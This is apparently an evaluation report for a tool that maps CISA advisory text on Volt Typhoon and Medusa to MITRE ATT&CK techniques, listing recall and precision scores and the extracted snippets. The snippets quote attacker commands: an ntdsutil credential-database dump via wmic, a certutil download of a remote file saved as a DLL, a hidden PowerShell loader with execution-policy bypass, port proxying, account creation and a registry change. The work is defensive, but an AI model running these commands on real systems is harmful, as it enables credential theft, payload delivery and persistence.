# Extractor on real CISA advisory PDFs, 2026-12-12

Recall 13/15 = 0.867. Precision 29/34 = 0.853. False positives: 5.

| Report | Hits | Missed | Acceptable found | False positives |
|---|---|---|---|---|
| aa23-144a_volt_typhoon_lotl.pdf | T1033 T1047 T1059.001 T1090 T1489 T1560.001 | T1003.002 | T1021.002 T1082 | T1136.001 |
| aa24-038a_volt_typhoon_ci.pdf | T1047 T1059.001 | - | T1003.001 T1033 T1059 T1082 T1090 T1105 T1112 T1113 T1218 T1560.001 | T1136.001 |
| aa25-071a_medusa.pdf | T1047 T1059.001 T1082 T1105 T1490 | T1112 | T1003.001 T1021.002 T1489 T1529 | T1136.001 T1547.001 T1563.002 |

## What the extractor found

### aa23-144a_volt_typhoon_lotl.pdf

- T1021.002 (program): `net use \\127.0.0.1\IPC$ /y /d`
- T1033 (attack_id): ``
- T1047 (program): `wmic process call create "cmd.exe /c mkdir C:\windows\Temp\McAfee_Logs & ntdsutil \"ac i ntds\" ifm \"create full C:\Windows\Temp\McAfee_Logs\"`
- T1059.001 (attack_id): ``
- T1082 (attack_id): ``
- T1090 (program): `netsh interface portproxy add v4tov4 listenport=50100 listenaddress=0.0.0.0 connectport=1433 connectaddress=<rfc1918 internal ip address>" where <rfc1918 intern`
- T1136.001 (program): `net user/group/use  netsh  nltest`
- T1489 (program): `net stop \`
- T1560.001 (program): `rar.exe a –{REDACTED} c:\Windows\temp\{REDACTED} D:\{REDACTED}\`

### aa24-038a_volt_typhoon_ci.pdf

- T1003.001 (attack_id): ``
- T1033 (attack_id): ``
- T1047 (program): `wmic process get name,processid   WMI command lists all running processes with`
- T1059 (attack_id): ``
- T1059.001 (attack_id): ``
- T1082 (attack_id): ``
- T1090 (attack_id): ``
- T1105 (attack_id): ``
- T1112 (attack_id): ``
- T1113 (attack_id): ``
- T1136.001 (program): `net user Lists all user accounts`
- T1218 (attack_id): ``
- T1560.001 (program): `rar.exe) [T1560.001]`

### aa25-071a_medusa.pdf

- T1003.001 (attack_id): ``
- T1021.002 (program): `net use`
- T1047 (attack_id): ``
- T1059.001 (program): `powershell -nop -w hidden -noni -ep bypass &([scriptblock]::create((  New-Object System.IO.StreamReader(  New-Object System.IO.Compression.GzipStream((  New-`
- T1082 (attack_id): ``
- T1105 (program): `certutil -f urlcache https://<domain>/<remotefile>.css <localfile>.dll`
- T1136.001 (program): `net user /add default <password> /domain [T1136.002]`
- T1489 (attack_id): ``
- T1490 (attack_id): ``
- T1529 (attack_id): ``
- T1547.001 (program): `reg add HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t`
- T1563.002 (program): `mstsc.exe /v:{hostname/ip} /u:{user} /p:{pass}`

